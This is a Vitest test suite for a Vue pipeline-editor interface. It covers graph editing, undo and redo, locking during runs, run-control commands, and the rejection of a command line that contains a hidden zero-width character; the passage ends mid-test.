// @vitest-environment happy-dom
// Pipeline editor UI: the gestures each view offers must become the right
// graph ops, the inspector must generate its form from Role properties, and
// run control must reach the host's UI commands.
import { readFileSync } from 'node:fs'
import { resolve } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { flushPromises, mount, type VueWrapper } from '@vue/test-utils'
import { effectScope, type EffectScope } from 'vue'
import { i18n, useNotify } from '@navide/plugin-ui/foundation'
import { registerCommand } from '@navide/plugin-ui/shared'
import { createMockBackend } from '../../../composables/__tests__/mockBackend'
import {
  applyGraphOps,
  type GraphNode,
  type GraphOp,
  type PipelineGraph,
  type RoleProperty,
} from '../../../lib/pipelineGraph'
import type { Role } from '../../../composables/useRoles'
import PipelineEditor from '../PipelineEditor.vue'
import PipelineInspector from '../PipelineInspector.vue'
import PipelineSwimlane from '../PipelineSwimlane.vue'
import PipelinePalette from '../PipelinePalette.vue'
import PipelineExecutions from '../PipelineExecutions.vue'
import { DND_NODE, DND_PALETTE, EMPTY_RUN, type RunSnapshot } from '../pipelineEditorModel'
import { laneBadges } from '../../../lib/pipelineGraphEdits'
import { refreshCommandApprovals } from '../../../composables/useCommandApprovals'

i18n.global.locale.value = 'en-US'

const slot = (id: string, label: string, roleKey = 'dev', extra: Partial<GraphNode> = {}): GraphNode => ({
  id, kind: 'slot', label, position: { x: 0, y: 0 }, stageId: undefined,
  slot: { agentKey: 'claude', roleKey, label, kickoffBody: 'Do {{task}}', isCommander: false },
  ...extra,
})
const edge = (from: string, to: string, kind: 'main' | 'reject' = 'main') =>
  ({ id: `${kind === 'reject' ? 'r' : 'e'}-${from}-${to}`, from, to, kind, ...(kind === 'reject' ? { maxLoops: 2 } : {}) })

/** trigger → plan → (fe, be) → gate → review, with review ↺ fe. */
function seedGraph(): PipelineGraph {
  return {
    version: 1,
    nodes: [
      { id: 'trigger', kind: 'trigger', label: 'Start', position: { x: 0, y: 0 } },
      slot('plan', 'Plan', 'planner'),
      slot('fe', 'Frontend'),
      slot('be', 'Backend'),
      { id: 'gate', kind: 'gate', label: 'Approve', position: { x: 0, y: 0 }, gate: { prompt: 'Check both' } },
      slot('review', 'Review', 'reviewer'),
    ],
    edges: [
      edge('trigger', 'plan'), edge('plan', 'fe'), edge('plan', 'be'),
      edge('fe', 'gate'), edge('be', 'gate'), edge('gate', 'review'), edge('review', 'fe', 'reject'),
    ],
  }
}

const devProps: RoleProperty[] = [
  { name: 'doneWhen', label: 'Done when', type: 'options', default: 'turnEnd', options: [{ value: 'turnEnd' }, { value: 'message' }] },
  { name: 'reportKey', label: 'Report key', type: 'string', displayOptions: { show: { doneWhen: ['message'] } } },
  { name: 'retries', label: 'Retries', type: 'number', default: 1 },
]
const roles: Role[] = [
  { key: 'planner', label: 'Planner', one_line: 'plans', system_prompt: '#' },
  { key: 'dev', label: 'Developer', one_line: 'builds', system_prompt: '#', properties: devProps },
  { key: 'reviewer', label: 'Reviewer', one_line: 'reviews', system_prompt: '#' },
]

function graphServer(initial = seedGraph()) {
  const mock = createMockBackend('connected')
  let stored = initial
  const send = mock.backend.send
  ;(mock.backend as { send: unknown }).send = async (type: string, payload: Record<string, unknown> = {}) => {
    await send(type, payload)
    const ok = (p: unknown) => ({ id: 't', type, ok: true, payload: p, error: null, timestamp: '' })
    if (type === 'pipelines.graph.get') return ok({ pipeline_id: 'p1', graph: stored, derived: false, stages: [] })
    if (type === 'pipelines.graph.apply') {
      stored = applyGraphOps(stored, payload.ops as GraphOp[])
      return ok({ pipeline_id: 'p1', graph: stored, stages: [] })
    }
    if (type === 'pipelines.graph.set') { stored = payload.graph as PipelineGraph; return ok({ pipeline_id: 'p1', graph: stored, stages: [] }) }
    if (type === 'tokens.snapshot') return ok(tokens)
    if (type === 'pipelines.list') return ok({ pipelines: [{ id: 'p1', name: 'This one' }, { id: 'p2', name: 'Reporter' }], active_pipeline_id: 'p1', path: '' })
    return ok(null)
  }
  return { mock, stored: () => stored, lastOps: () => mock.sent.filter((s) => s.type === 'pipelines.graph.apply').at(-1)?.payload.ops as GraphOp[] | undefined }
}

let tokens: unknown = { workspace_path: '/ws', workspace: { current_run: null, runs: [] } }

/** Open the Recover menu inside `within` and pick one of its actions. */
async function recover(w: VueWrapper, within: string, action: string): Promise<void> {
  await w.get(`${within} .pam-trigger`).trigger('click')
  await w.get(`.pam-list [data-action="${action}"]`).trigger('click')
  await flushPromises()
}

describe('PipelineEditor', () => {
  let wrapper: VueWrapper | undefined
  let scope: EffectScope | undefined
  beforeEach(() => {
    try { localStorage.clear() } catch { /* none */ }
  })
  afterEach(() => { wrapper?.unmount(); wrapper = undefined; scope?.stop(); scope = undefined })

  async function mountEditor(opts: { run?: RunSnapshot; locked?: boolean; graph?: PipelineGraph } = {}) {
    const server = graphServer(opts.graph)
    scope = effectScope()
    const w = scope.run(() => mount(PipelineEditor, {
      props: { backend: server.mock.backend, pipelineId: 'p1', roles, workspacePath: '/ws', run: opts.run ?? EMPTY_RUN, locked: !!opts.locked },
      global: { plugins: [i18n], stubs: { teleport: true, PipelineCanvas: { name: 'PipelineCanvas', template: '<div class="canvas-stub" />' } } },
      attachTo: document.body,
    }))!
    wrapper = w
    await flushPromises()
    return { w, server }
  }

  it('says which character a command may not hold, in words of its own', async () => {
    const g = seedGraph()
    g.nodes.push({ id: 'c1', kind: 'command', label: 'QC', position: { x: 0, y: 0 }, command: { command: 'sh qc.sh' } })
    g.edges.push({ id: 'e-c1', from: 'trigger', to: 'c1', kind: 'main' })
    const { w, server } = await mountEditor({ graph: g })
    await w.find('.lane-card[data-node-id="c1"]').trigger('click')
    const before = useNotify().toasts.value.length
    await w.get('[data-field="command-line"]').setValue('sh qc.sh\u200d') // and change
    await flushPromises()
    const said = useNotify().toasts.value.slice(before).map((x) => x.message)
    expect(said).toEqual([i18n.global.t('pipelineErrors.graph.command-hidden-char', { label: 'QC', char: 'U+200D' })])
    expect(said[0]).toContain('U+200D')
    expect(said[0]).toContain('not saved')
    // Nothing was sent to be stored, and what can be approved is the old line.
    expect(server.mock.sent.filter((s) => /^pipelines\.graph\.(apply|set)$/.test(s.type))).toEqual([])
    expect(server.stored().nodes.find((n) => n.id === 'c1')?.command).toEqual({ command: 'sh qc.sh' })
    expect(w.get('[data-field="command-review"]').element.textContent).toBe('sh qc.sh')
    // The field, as it is now (no claim that it should be): what was typed
    // stays until the Inspector renders again, then the stored line is back.
    const field = () => (w.get('[data-field="command-line"]').element as HTMLTextAreaElement).value
    expect(field()).toBe('sh qc.sh\u200d')
    w.findComponent(PipelineInspector).vm.$forceUpdate()
    await flushPromises()
    expect(field()).toBe('sh qc.sh')
  })

  it('starts in the swimlane with one column per layer', async () => {
    const { w } = await mountEditor()
    const titles = w.findAll('.lane .lane-title').map((t) => t.text())
    expect(titles).toEqual(['Layer 1', 'Layer 2', 'Checkpoint', 'Layer 4'])
    expect(w.findAll('.lane')[1].findAll('.lane-card')).toHaveLength(2)
  })

  it('adds a picked role as a new layer after the selected step, wired and placed', async () => {
    const { w, server } = await mountEditor()
    await w.find('.lane-card[data-node-id="plan"]').trigger('click')
    await w.findAll('.pe-palette .pp-item')[2].trigger('click') // Reviewer (sorted)
    await flushPromises()

    const ops = server.lastOps()!
    expect(ops[0]).toMatchObject({ op: 'add_node', node: { kind: 'slot', slot: { roleKey: 'reviewer', label: 'Reviewer' } }, after: ['plan'], before: ['fe', 'be'] })
    expect(ops.slice(1).every((o) => o.op === 'move_node')).toBe(true)
    // The new step is selected for configuring.
    expect(w.find('.pi-title').text()).toBe('Reviewer')
  })

  it('quick-adds a parallel step from a column\'s "+" button', async () => {
    const { w, server } = await mountEditor()
    await w.findAll('.lane')[3].find('.lane-add').trigger('click')
    await flushPromises()
    expect(w.find('.pe-quick').exists()).toBe(true)
    await w.find('.pe-quick .pp-item').trigger('click')
    await flushPromises()

    const add = server.lastOps()!.find((o) => o.op === 'add_node')!
    expect(add).toMatchObject({ op: 'add_node' })
    const added = server.stored().nodes.at(-1)!
    expect(server.stored().edges.some((e) => e.from === 'gate' && e.to === added.id)).toBe(true)
    expect(w.find('.pe-quick').exists()).toBe(false)
  })

  it('moves a card dropped on another column', async () => {
    const { w, server } = await mountEditor()
    const data = new Map<string, string>([[DND_NODE, 'be']])
    const dataTransfer = { types: [DND_NODE], getData: (k: string) => data.get(k) ?? '', dropEffect: '' }
    await w.findAll('.lane')[3].trigger('drop', { dataTransfer })
    await flushPromises()
    expect(server.lastOps()![0]).toEqual({ op: 'remove_node', id: 'be', reconnect: true })
  })

  it('refuses to reorder columns of a graph with a gate, and says where to do it', async () => {
    const { w, server } = await mountEditor()
    const before = useNotify().toasts.value.length
    await w.findAll('.lane')[0].findAll('.lane-tool')[1].trigger('click') // move right
    await flushPromises()
    expect(server.lastOps()).toBeUndefined()
    expect(useNotify().toasts.value.slice(before).at(-1)?.message).toContain('Change it on the canvas')
  })

  it('undoes and redoes with the keyboard', async () => {
    const { w, server } = await mountEditor()
    await w.find('.lane-card[data-node-id="be"]').trigger('keydown', { key: 'Delete' })
    await flushPromises()
    expect(server.stored().nodes.some((n) => n.id === 'be')).toBe(false)

    await w.find('.pe').trigger('keydown', { key: 'z', metaKey: true })
    await flushPromises()
    expect(server.stored().nodes.some((n) => n.id === 'be')).toBe(true)

    await w.find('.pe').trigger('keydown', { key: 'z', metaKey: true, shiftKey: true })
    await flushPromises()
    expect(server.stored().nodes.some((n) => n.id === 'be')).toBe(false)
  })

  it('ignores a keyboard undo made while an edit is still saving, without a toast', async () => {
    const { w, server } = await mountEditor()
    await w.find('.lane-card[data-node-id="be"]').trigger('keydown', { key: 'Delete' })
    await flushPromises()
    let release!: () => void
    const held = new Promise<void>((r) => { release = r })
    const send = server.mock.backend.send
    ;(server.mock.backend as { send: unknown }).send = async (type: string, payload: Record<string, unknown> = {}) => {
      if (type === 'pipelines.graph.apply') await held
      return send(type, payload)
    }
    await w.find('.lane-card[data-node-id="fe"]').trigger('keydown', { key: 'Delete' })
    const before = useNotify().toasts.value.length
    await w.find('.pe').trigger('keydown', { key: 'z', metaKey: true })
    await flushPromises()
    release()
    await flushPromises()
    expect(useNotify().toasts.value.slice(before)).toEqual([])
    expect(server.stored().nodes.some((n) => n.id === 'be' || n.id === 'fe')).toBe(false)
  })

  it('switches to the canvas when a loop badge is clicked and remembers the view', async () => {
    const { w } = await mountEditor()
    await w.find('.lane-card[data-node-id="review"] .pnc-badge').trigger('click')
    await flushPromises()
    expect(w.find('.canvas-stub').exists()).toBe(true)
    expect(localStorage.getItem('pipeline-editor-view')).toBe('canvas')
  })

  it('stops the view morph when it is unmounted mid-switch', async () => {
    const { w } = await mountEditor()
    await w.find('.lane-card[data-node-id="review"] .pnc-badge').trigger('click')
    w.unmount()
    wrapper = undefined
    const raf = vi.spyOn(window, 'requestAnimationFrame')
    // The stubbed canvas never reports ready, so the switch waits out its 600ms fallback.
    await new Promise((r) => setTimeout(r, 700))
    expect(raf).not.toHaveBeenCalled()
    raf.mockRestore()
  })

  it('changes a reject loop\'s retry limit as one undoable command', async () => {
    const { w, server } = await mountEditor()
    await w.findAll('.pe-seg-btn')[1].trigger('click') // canvas
    await flushPromises()
    w.findComponent({ name: 'PipelineCanvas' }).vm.$emit('select-edge', 'r-review-fe')
    await flushPromises()
    expect(w.find('.pe-edge-panel').text()).toContain('Review sends work back to Frontend')
    await w.findAll('.pe-stepper button')[1].trigger('click') // +
    await flushPromises()
    expect(server.lastOps()).toEqual([
      { op: 'remove_edge', id: 'r-review-fe' },
      { op: 'add_edge', edge: { id: 'r-review-fe', from: 'review', to: 'fe', kind: 'reject', maxLoops: 3 } },
    ])
    expect(w.find('.pe-stepper-value').text()).toBe('at most 3×')
  })

  it('turns a link out of a step into a branch and edits its value, one command each', async () => {
    const { w, server } = await mountEditor()
    await w.findAll('.pe-seg-btn')[1].trigger('click') // canvas
    await flushPromises()
    w.findComponent({ name: 'PipelineCanvas' }).vm.$emit('select-edge', 'e-plan-fe')
    await flushPromises()
    const panel = w.find('.pe-edge-panel')
    expect(panel.text()).toContain('Link')
    await panel.find('select').setValue('branch')
    await flushPromises()
    expect(server.lastOps()).toEqual([
      { op: 'remove_edge', id: 'e-plan-fe' },
      { op: 'add_edge', edge: { id: 'b-plan-fe', from: 'plan', to: 'fe', kind: 'branch', when: 'default' } },
    ])
    const when = w.find('.pe-edge-panel input')
    await when.setValue('approved')
    await flushPromises()
    expect(server.lastOps()).toEqual([
      { op: 'remove_edge', id: 'b-plan-fe' },
      { op: 'add_edge', edge: { id: 'b-plan-fe', from: 'plan', to: 'fe', kind: 'branch', when: 'approved' } },
    ])
  })

  it('offers no link kinds for a link out of the trigger', async () => {
    const { w } = await mountEditor()
    await w.findAll('.pe-seg-btn')[1].trigger('click')
    await flushPromises()
    w.findComponent({ name: 'PipelineCanvas' }).vm.$emit('select-edge', 'e-trigger-plan')
    await flushPromises()
    expect(w.find('.pe-edge-panel').exists()).toBe(false)
  })

  it('locks every edit while the pipeline runs', async () => {
    const { w, server } = await mountEditor({ locked: true })
    expect(w.find('.pe-lock').exists()).toBe(true)
    expect(w.find('.lane-add').exists()).toBe(false)
    expect(w.findAll('.pe-palette .pp-item').every((b) => b.attributes('disabled') !== undefined)).toBe(true)
    await w.find('.lane-card[data-node-id="be"]').trigger('keydown', { key: 'Delete' })
    await flushPromises()
    expect(server.lastOps()).toBeUndefined()
  })

  it('passes a gate through the host command, with the node id', async () => {
    const calls: unknown[] = []
    registerCommand('ui.pipeline.gate_pass', (args) => { calls.push(args) })
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: 'gate', nodes: { gate: { status: 'awaiting' } } }
    const { w } = await mountEditor({ run, locked: true })
    await w.find('.lane-card[data-node-id="gate"]').trigger('click')
    await flushPromises()
    await w.find('.pi-decision .pi-btn--primary').trigger('click')
    await flushPromises()
    expect(calls).toEqual([{ nodeId: 'gate' }])
  })

  it('retries a failed step by resuming when it is the first unfinished one, else by restarting from it', async () => {
    const resumed: unknown[] = []
    const restarted: unknown[] = []
    registerCommand('ui.pipeline.resume', (args) => { resumed.push(args) })
    registerCommand('ui.pipeline.restart_from', (args) => { restarted.push(args) })
    const run: RunSnapshot = { pipelineId: 'p1', runId: 'r1', state: 'aborted', gate: null, nodes: { plan: { status: 'done' }, fe: { status: 'failed' }, be: { status: 'done' } } }
    const { w } = await mountEditor({ run })
    await w.find('.lane-card[data-node-id="fe"]').trigger('click')
    await flushPromises()
    await recover(w, '.pi-foot', 'retry')
    expect(resumed).toEqual([{ pipelineId: 'p1', runId: 'r1' }])
    expect(restarted).toEqual([])
    // review failed while an earlier layer is still unfinished (fe): a resume
    // would start there, so the retry restarts from review instead.
    await w.setProps({ run: { ...run, nodes: { plan: { status: 'done' }, fe: { status: 'failed' }, be: { status: 'done' }, review: { status: 'failed' } } } })
    await w.find('.lane-card[data-node-id="review"]').trigger('click')
    await flushPromises()
    await recover(w, '.pi-foot', 'retry')
    expect(restarted).toEqual([{ nodeId: 'review', pipelineId: 'p1', runId: 'r1' }])
    expect(resumed).toHaveLength(1)
  })

  it('retries one failed command of a layer by resuming, which keeps the ones that passed', async () => {
    const resumed: unknown[] = []
    const restarted: unknown[] = []
    registerCommand('ui.pipeline.resume', (args) => { resumed.push(args) })
    registerCommand('ui.pipeline.restart_from', (args) => { restarted.push(args) })
    const ids = ['a', 'b', 'c', 'd']
    const graph: PipelineGraph = {
      version: 1,
      nodes: [
        { id: 'trigger', kind: 'trigger', label: 'Start', position: { x: 0, y: 0 } },
        ...[...ids, 'after'].map((id): GraphNode => ({ id, kind: 'command', label: id, position: { x: 0, y: 0 }, command: { command: `run ${id}` } })),
      ],
      edges: ids.flatMap((id) => [edge('trigger', id), edge(id, 'after')]),
    }
    const done = { a: { status: 'done' }, c: { status: 'done' }, d: { status: 'done' } } as const
    const run: RunSnapshot = { pipelineId: 'p1', state: 'aborted', gate: null, nodes: { ...done, b: { status: 'failed' }, after: { status: 'pending' } } }
    const { w } = await mountEditor({ run, graph })
    await w.find('.lane-card[data-node-id="b"]').trigger('click')
    await flushPromises()
    await recover(w, '.pi-foot', 'retry')
    expect(restarted).toEqual([])
    expect(resumed).toHaveLength(1)
    // b failed but its error link took over: the run went on, so there is
    // nothing to retry.
    await w.setProps({ run: { ...run, nodes: { ...done, b: { status: 'failed', errorRouted: true }, after: { status: 'failed' } } } })
    await recover(w, '.pi-foot', 'retry')
    expect(w.get('.pam-list [data-action="retry"]').text()).toContain(i18n.global.t('pipelineEditor.inspector.retry-blocked-routed'))
    expect(restarted).toEqual([])
    expect(resumed).toHaveLength(1)
  })

  it('adds a sub-pipeline from the palette, calling another pipeline', async () => {
    const { w, server } = await mountEditor()
    await w.find('.lane-card[data-node-id="review"]').trigger('click')
    const item = w.findAll('.pe-palette .pp-item').find((b) => b.text().includes('Sub-pipeline'))!
    await item.trigger('click')
    await flushPromises()
    const add = server.lastOps()![0] as { op: string; node: { kind: string; subpipeline: unknown } }
    expect(add.op).toBe('add_node')
    expect(add.node.kind).toBe('subpipeline')
    expect(add.node.subpipeline).toEqual({ pipelineId: 'p2', task: '{{task}}', wait: true })
  })

  it('starts a run from the toolbar through ui.pipeline.start, with this pipeline and the task', async () => {
    const calls: unknown[] = []
    registerCommand('ui.pipeline.start', (args) => { calls.push(args) })
    const { w } = await mountEditor()
    const btn = w.find('.pe-start-btn')
    expect(btn.text()).toBe('▶ Run Pipeline')
    expect(btn.attributes('disabled')).toBeDefined()
    await w.find('.pe-start-input').setValue('  Ship it  ')
    expect(btn.attributes('disabled')).toBeUndefined()
    await w.find('.pe-start').trigger('submit')
    await flushPromises()
    expect(calls).toEqual([{ pipelineId: 'p1', task: 'Ship it', origin: 'user' }])
    expect((w.find('.pe-start-input').element as HTMLInputElement).value).toBe('')
  })

  it('keeps the task when the start is refused, and offers no start while a run is going', async () => {
    registerCommand('ui.pipeline.start', () => { throw new Error('nope') })
    const { w } = await mountEditor()
    await w.find('.pe-start-input').setValue('Ship it')
    await w.find('.pe-start').trigger('submit')
    await flushPromises()
    expect((w.find('.pe-start-input').element as HTMLInputElement).value).toBe('Ship it')
    await w.setProps({ run: { pipelineId: 'other', state: 'running', gate: null, nodes: {} } })
    expect(w.find('.pe-start').exists()).toBe(false)
  })

  it('resets a finished run of this pipeline from Executions through ui.pipeline.reset', async () => {
    const calls: unknown[] = []
    registerCommand('ui.pipeline.reset', (args) => { calls.push(args) })
    const run: RunSnapshot = { pipelineId: 'p1', state: 'aborted', gate: null, nodes: {} }
    const { w } = await mountEditor({ run })
    await w.findAll('.pe-seg-btn')[2].trigger('click')
    await flushPromises()
    await w.find('.px-bar .pam-trigger').trigger('click')
    const reset = w.find('.pam-list [data-action="reset"]')
    expect(reset.find('.pam-label').text()).toBe('Reset')
    expect(reset.classes()).toContain('is-danger')
    await reset.trigger('click')
    await flushPromises()
    // The host asks first, naming every pane it would close; an MCP reset
    // (no confirm flag) keeps going straight through.
    expect(calls).toEqual([{ confirm: true }])
  })

  it('asks the host to confirm an Abort from Executions; MCP aborts stay unconfirmed (D4)', async () => {
    const calls: unknown[] = []
    registerCommand('ui.pipeline.abort', (args) => { calls.push(args) })
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: null, nodes: {} }
    const { w } = await mountEditor({ run })
    await w.findAll('.pe-seg-btn')[2].trigger('click')
    await flushPromises()
    await w.get('.px-bar .px-btn--danger').trigger('click')
    await flushPromises()
    expect(calls).toEqual([{ confirm: true }])
  })

  it('points an empty Executions at the Run box, in the middle of the page (D5)', async () => {
    tokens = { workspace_path: '/ws', workspace: { current_run: null, runs: [] } }
    const { w } = await mountEditor()
    await w.findAll('.pe-seg-btn')[2].trigger('click')
    await flushPromises()
    const empty = w.get('.px-placeholder')
    expect(empty.text()).toContain(i18n.global.t('pipelineEditor.exec.empty-title'))
    expect(empty.text()).toContain(i18n.global.t('pipelineEditor.exec.empty-body'))
    // It used to say "Pick a run" with no run to pick.
    expect(empty.text()).not.toContain('Pick a run')
    expect(w.find('.px-list .px-empty').exists()).toBe(false)
    await empty.get('[data-test="exec-run"]').trigger('click')
    await flushPromises()
    expect(w.find('.pe-main').exists()).toBe(true)
    expect(document.activeElement).toBe(w.get('.pe-start-input').element)
  })

  it('says why Run is disabled', async () => {
    const { w } = await mountEditor()
    const btn = w.find('.pe-start-btn')
    expect(btn.attributes('title')).toBe(i18n.global.t('pipelineEditor.run.blocked-task'))
    await w.find('.pe-start-input').setValue('Ship it')
    expect(btn.attributes('title')).toBeUndefined()
    await w.setProps({ workspacePath: '' })
    expect(btn.attributes('title')).toBe(i18n.global.t('pipelineEditor.run.blocked-workspace'))
  })

  it('lets a link out of a sub-pipeline be a branch or an error link', async () => {
    const g = seedGraph()
    g.nodes.push({ id: 'call', kind: 'subpipeline', label: 'Call', position: { x: 0, y: 0 }, subpipeline: { pipelineId: 'p2', task: '{{task}}', wait: true } })
    g.edges.push(edge('plan', 'call'), edge('call', 'review'))
    const server = graphServer(g)
    scope = effectScope()
    const w = scope.run(() => mount(PipelineEditor, {
      props: { backend: server.mock.backend, pipelineId: 'p1', roles, workspacePath: '/ws', run: EMPTY_RUN, locked: false },
      global: { plugins: [i18n], stubs: { teleport: true, PipelineCanvas: { name: 'PipelineCanvas', template: '<div class="canvas-stub" />' } } },
      attachTo: document.body,
    }))!
    wrapper = w
    await flushPromises()
    await w.findAll('.pe-seg-btn')[1].trigger('click')
    await flushPromises()
    w.findComponent({ name: 'PipelineCanvas' }).vm.$emit('select-edge', 'e-call-review')
    await flushPromises()
    const panel = w.find('.pe-edge-panel')
    expect(panel.exists()).toBe(true)
    expect(panel.findAll('option').map((o) => o.attributes('value'))).toEqual(['main', 'branch', 'error'])
  })

  it('disables the Sub-pipeline item, saying why, when there is no other pipeline', async () => {
    const server = graphServer()
    const send = server.mock.backend.send
    ;(server.mock.backend as { send: unknown }).send = async (type: string, payload?: Record<string, unknown>) =>
      type === 'pipelines.list'
        ? { id: 't', type, ok: true, error: null, timestamp: '', payload: { pipelines: [{ id: 'p1', name: 'This one' }] } }
        : send(type, payload)
    scope = effectScope()
    const w = scope.run(() => mount(PipelineEditor, {
      props: { backend: server.mock.backend, pipelineId: 'p1', roles, workspacePath: '/ws', run: EMPTY_RUN, locked: false },
      global: { plugins: [i18n], stubs: { teleport: true, PipelineCanvas: { name: 'PipelineCanvas', template: '<div class="canvas-stub" />' } } },
      attachTo: document.body,
    }))!
    wrapper = w
    await flushPromises()
    const item = w.findAll('.pe-palette .pp-item').find((b) => b.text().includes('Sub-pipeline'))!
    expect(item.attributes('disabled')).toBeDefined()
    expect(item.attributes('title')).toBe(i18n.global.t('pipelineEditor.error.subpipeline-none'))
    const before = server.mock.sent.filter((s) => s.type === 'pipelines.graph.apply').length
    await item.trigger('click')
    await flushPromises()
    expect(server.mock.sent.filter((s) => s.type === 'pipelines.graph.apply').length).toBe(before)
  })

  it('reports a run command the host does not know instead of failing silently', async () => {
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: 'gate', nodes: { gate: { status: 'awaiting' } } }
    const { w } = await mountEditor({ run, locked: true })
    const before = useNotify().toasts.value.length
    await w.find('.lane-card[data-node-id="gate"]').trigger('click')
    await flushPromises()
    await w.find('.pi-decision .pi-btn:not(.pi-btn--primary)').trigger('click') // send back
    await flushPromises()
    // Said in the UI language; the host's own sentence is behind Details (B2).
    const toast = useNotify().toasts.value.slice(before).at(-1)
    expect(toast?.message).toBe('The run did not accept that command.')
    expect(toast?.action?.label).toBe('Details')
    toast?.action?.run()
    expect(useNotify().dialog.value?.message).toContain('ui.pipeline.gate_reject')
    useNotify().resolveDialog(true)
  })

  it('says a refused run command in the UI language, naming the gate by its label (B2)', async () => {
    registerCommand('ui.pipeline.gate_pass', () => {
      throw Object.assign(new Error('ui.pipeline.gate_pass: the run is waiting on gate "other", not "gate"'), { code: 'wrong-gate', params: { gate: 'other', asked: 'gate' } })
    })
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: 'gate', nodes: { gate: { status: 'awaiting' } } }
    const { w } = await mountEditor({ run, locked: true })
    const before = useNotify().toasts.value.length
    await w.find('.lane-card[data-node-id="gate"]').trigger('click')
    await flushPromises()
    await w.find('.pi-decision .pi-btn--primary').trigger('click') // approve
    await flushPromises()
    const message = useNotify().toasts.value.slice(before).at(-1)?.message ?? ''
    // "other" is not a node here, so it stays its id; "gate" is the gate's label.
    expect(message).toBe('The run is waiting at other, not at Approve.')
  })

  it('a person\'s Send Back asks the host to confirm a run-ending reject (B4)', async () => {
    const calls: unknown[] = []
    registerCommand('ui.pipeline.gate_reject', (args) => { calls.push(args) })
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: 'gate', nodes: { gate: { status: 'awaiting' } } }
    const { w } = await mountEditor({ run, locked: true })
    await w.find('.lane-card[data-node-id="gate"]').trigger('click')
    await flushPromises()
    await w.find('.pi-decision .pi-btn:not(.pi-btn--primary)').trigger('click')
    await flushPromises()
    expect(calls).toEqual([expect.objectContaining({ nodeId: 'gate', confirm: true })])
  })

  it('shows a run strip with progress and what is running, in every editor view', async () => {
    const now = Date.now()
    const run: RunSnapshot = {
      pipelineId: 'p1', state: 'running', gate: null,
      nodes: {
        plan: { status: 'done' },
        fe: { status: 'running', startedAt: new Date(now - 30_000).toISOString() },
        be: { status: 'running', startedAt: new Date(now - 10_000).toISOString() },
      },
    }
    const { w } = await mountEditor({ run, locked: true })
    const strip = w.find('.pe-run')
    expect(strip.exists()).toBe(true)
    expect(strip.text()).toContain('1 of 5 steps')
    expect(strip.text()).toContain('Frontend')
    expect(strip.text()).toContain('Backend')
  })

  it('turns the run strip into a call to review a waiting gate', async () => {
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: 'gate', nodes: { plan: { status: 'done' }, gate: { status: 'awaiting' } } }
    const { w } = await mountEditor({ run, locked: true })
    const strip = w.find('.pe-run')
    expect(strip.classes()).toContain('is-gate')
    expect(strip.text()).toContain('Approve')
    await strip.find('.pe-run-act').trigger('click')
    await flushPromises()
    expect(w.find('.pi-title').text()).toBe('Approve')
    expect(w.find('.pi-decision').exists()).toBe(true)
  })

  it('has no run strip for another pipeline\'s run', async () => {
    const run: RunSnapshot = { pipelineId: 'other', state: 'running', gate: null, nodes: {} }
    const { w } = await mountEditor({ run })
    expect(w.find('.pe-run').exists()).toBe(false)
  })

  it('marks the swimlane link into a running layer as live and out of a finished one as done', async () => {
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: null, nodes: { plan: { status: 'done' }, fe: { status: 'running' }, be: { status: 'pending' } } }
    const { w } = await mountEditor({ run, locked: true })
    const gutters = w.findAll('.lane-gutter')
    expect(gutters[1].classes()).toContain('is-live') // plan → (fe, be)
    expect(gutters[0].classes()).toContain('is-done') // trigger → plan
    expect(gutters[2].classes()).not.toContain('is-live')
  })

  it('shows run state on the cards', async () => {
    const now = Date.now()
    const run: RunSnapshot = {
      pipelineId: 'p1', state: 'running', gate: null,
      nodes: {
        plan: { status: 'done', startedAt: new Date(now - 252_000).toISOString(), endedAt: new Date(now).toISOString(), tokens: 38_200 },
        fe: { status: 'running', startedAt: new Date(now - 30_000).toISOString() },
      },
    }
    const { w } = await mountEditor({ run, locked: true })
    const plan = w.find('.lane-card[data-node-id="plan"]')
    expect(plan.classes()).toContain('is-done')
    expect(plan.text()).toContain('4m12s')
    expect(plan.text()).toContain('38k tok')
    expect(w.find('.lane-card[data-node-id="fe"]').classes()).toContain('is-running')
  })
})

describe('PipelineInspector', () => {
  let scope: EffectScope | undefined
  afterEach(() => { scope?.stop(); scope = undefined })

  function mountInspector(node: GraphNode, extra: Record<string, unknown> = {}) {
    const mock = createMockBackend('connected')
    scope = effectScope()
    return scope.run(() => mount(PipelineInspector, {
      props: {
        backend: mock.backend, graph: seedGraph(), node, stage: null, roles,
        agentOptions: [{ key: 'claude', label: 'Claude' }, { key: 'codex', label: 'Codex' }],
        run: EMPTY_RUN, now: Date.now(), locked: false, workspacePath: '/ws', pipelineId: 'p1', ...extra,
      },
      global: { plugins: [i18n], stubs: { teleport: true } },
    }))!
  }

  it('edits a sub-pipeline\'s pipeline and task template', async () => {
    const node: GraphNode = { id: 'call', kind: 'subpipeline', label: 'Call', position: { x: 0, y: 0 }, subpipeline: { pipelineId: 'p2', task: '{{task}}', wait: true } }
    const mock = createMockBackend('connected')
    ;(mock.backend as { send: unknown }).send = async (type: string) => ({
      id: 't', type, ok: true, error: null, timestamp: '',
      payload: type === 'pipelines.list' ? { pipelines: [{ id: 'p1', name: 'This' }, { id: 'p2', name: 'Reporter' }, { id: 'p3', name: 'Fixer' }] } : null,
    })
    scope = effectScope()
    const w = scope.run(() => mount(PipelineInspector, {
      props: {
        backend: mock.backend, graph: seedGraph(), node, stage: null, roles, agentOptions: [], pipelineId: 'p1',
        run: { ...EMPTY_RUN, pipelineId: 'p1' }, now: Date.now(), locked: false, workspacePath: '/ws',
      },
      global: { plugins: [i18n] },
    }))!
    await flushPromises()
    const options = w.findAll('[data-field="subpipeline-pipeline"] option').map((o) => o.text())
    expect(options).toContain('Fixer')
    expect(options).not.toContain('This')
    await w.find('[data-field="subpipeline-pipeline"]').setValue('p3')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'update_node', id: 'call', subpipeline: { pipelineId: 'p3' } }])
    await w.find('[data-field="subpipeline-task"]').setValue('summarise: {{prev.summary}}')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'update_node', id: 'call', subpipeline: { task: 'summarise: {{prev.summary}}' } }])
    await w.find('[data-field="retry-tries"]').setValue('2')
